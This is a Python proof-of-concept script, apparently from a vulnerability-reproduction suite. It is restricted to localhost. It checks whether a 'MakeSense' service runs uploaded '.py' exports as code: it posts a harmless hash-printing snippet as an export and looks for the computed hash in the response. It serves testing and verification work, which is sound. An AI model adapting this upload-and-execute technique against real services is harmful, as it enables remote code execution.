"""MakeSense variant: a second `.py` export runs stdlib code (prints a SHA-256 of a
nonce, which the stored text does not contain).

Single-target three-state PoC: argv[1] is the base URL (127.0.0.1 only). Prints
reproduced (exit 0), not_reproduced (exit 1) or inconclusive (exit 2).
"""
import json
import secrets
import sys
import urllib.error
import urllib.request


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


_OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect())
BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else ""


def call(method, path, user=None, body=None):
    """(status, parsed JSON or text, headers) of one request to BASE; raises OSError
    when the service does not answer."""
    data = None if body is None else json.dumps(body).encode()
    headers = {"Content-Type": "application/json"} if data is not None else {}
    if user:
        headers["Authorization"] = "Bearer tok_" + user
    req = urllib.request.Request(BASE + path, data=data, method=method, headers=headers)
    try:
        with _OPENER.open(req, timeout=10) as resp:
            status, raw, hdrs = resp.status, resp.read(), resp.headers
    except urllib.error.HTTPError as exc:
        status, raw, hdrs = exc.code, exc.read(), exc.headers
    text = raw.decode("utf-8", "replace")
    try:
        return status, json.loads(text), hdrs
    except ValueError:
        return status, text, hdrs


def attack():
    import hashlib
    nonce = secrets.token_hex(12)
    code = f"import hashlib; print(hashlib.sha256(b'{nonce}').hexdigest())"
    s, body, _ = call("POST", "/exports", "bob",
                      {"filename": "report.py", "recognized_text": code + "\n"})
    if s != 200:
        return False
    s, body, _ = call("GET", body["url"], "bob")
    return s == 200 and hashlib.sha256(nonce.encode()).hexdigest() in json.dumps(body)


def verdict(word):
    print(word)
    sys.exit({"reproduced": 0, "not_reproduced": 1, "inconclusive": 2}[word])


def main():
    if not BASE.startswith("http://127.0.0.1:"):
        verdict("inconclusive")
    try:
        reproduced = attack()
    except (OSError, ValueError, KeyError, TypeError):
        verdict("inconclusive")
    verdict("reproduced" if reproduced else "not_reproduced")


main()
